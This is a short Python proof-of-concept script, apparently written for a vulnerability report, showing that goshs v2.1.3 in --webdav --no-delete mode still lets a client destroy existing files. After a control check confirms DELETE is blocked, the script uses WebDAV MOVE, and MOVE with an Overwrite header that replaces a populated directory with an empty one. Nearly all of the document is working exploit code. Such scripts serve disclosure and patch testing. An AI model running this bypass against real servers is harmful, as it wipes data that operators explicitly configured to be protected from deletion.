#!/usr/bin/env python3
"""goshs v2.1.3 --webdav --no-delete bypass: WebDAV MOVE (and COPY) with
Overwrite removes existing files although DELETE is forbidden."""
import sys, os, urllib.request, urllib.error, urllib.parse

def req(method, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def main():
    if len(sys.argv) != 2:
        print("usage: proof.py http://127.0.0.1:8000"); return 1
    base = sys.argv[1].rstrip("/")
    u = urllib.parse.urlparse(base)
    dav = "%s://%s:%d" % (u.scheme, u.hostname, (u.port or 8000) + 1)
    tag = os.urandom(4).hex()
    ok = True

    # --- setup: create pre-existing data (uploads are allowed) ---
    f = "/victim-%s.txt" % tag
    d = "/vdir-%s/" % tag
    e = "/empty-%s/" % tag
    s, _ = req("PUT", dav + f, b"precious file " + tag.encode()); print("setup PUT", f, s)
    s1, _ = req("MKCOL", dav + d); s2, _ = req("PUT", dav + d + "data.txt", b"precious dir data")
    s3, _ = req("MKCOL", dav + e); print("setup MKCOL/PUT/MKCOL", s1, s2, s3)
    if req("GET", dav + f)[0] != 200 or req("GET", dav + d + "data.txt")[0] != 200:
        print("setup failed"); return 1

    # --- control: DELETE is denied by --no-delete on both ports ---
    s_dav, _ = req("DELETE", dav + f)
    s_http, _ = req("DELETE", base + f)
    still = req("GET", dav + f)[0]
    print("control: WebDAV DELETE ->", s_dav, "| HTTP DELETE ->", s_http, "| file still there ->", still)
    if s_dav != 403 or still != 200 or 200 <= s_http < 300:
        print("control did not hold (server not in --no-delete mode?)"); return 1
    s_dav2, _ = req("DELETE", dav + d)
    if s_dav2 != 403 or req("GET", dav + d + "data.txt")[0] != 200:
        print("control (dir) did not hold"); return 1
    print("control: WebDAV DELETE of directory ->", s_dav2, "(denied)")

    # --- gap 1: MOVE an existing file away -> gone from its path ---
    s, _ = req("MOVE", dav + f, headers={"Destination": dav + "/moved-%s.txt" % tag})
    g = req("GET", dav + f)[0]
    gh = req("GET", base + f)[0]
    print("gap1: MOVE", f, "->", s, "| GET original (dav/http) ->", g, gh)
    gap1 = 200 <= s < 300 and g == 404

    # --- gap 2: MOVE empty collection over populated one with Overwrite: T ---
    s, _ = req("MOVE", dav + e, headers={"Destination": dav + d, "Overwrite": "T"})
    g = req("GET", dav + d + "data.txt")[0]
    gh = req("GET", base + d + "data.txt")[0]
    print("gap2: MOVE", e, "over", d, "->", s, "| GET", d + "data.txt (dav/http) ->", g, gh)
    gap2 = 200 <= s < 300 and g == 404 and gh == 404

    if gap1 and gap2:
        print("PROOF: OK"); return 0
    print("gap not shown"); return 1

if __name__ == "__main__":
    sys.exit(main())
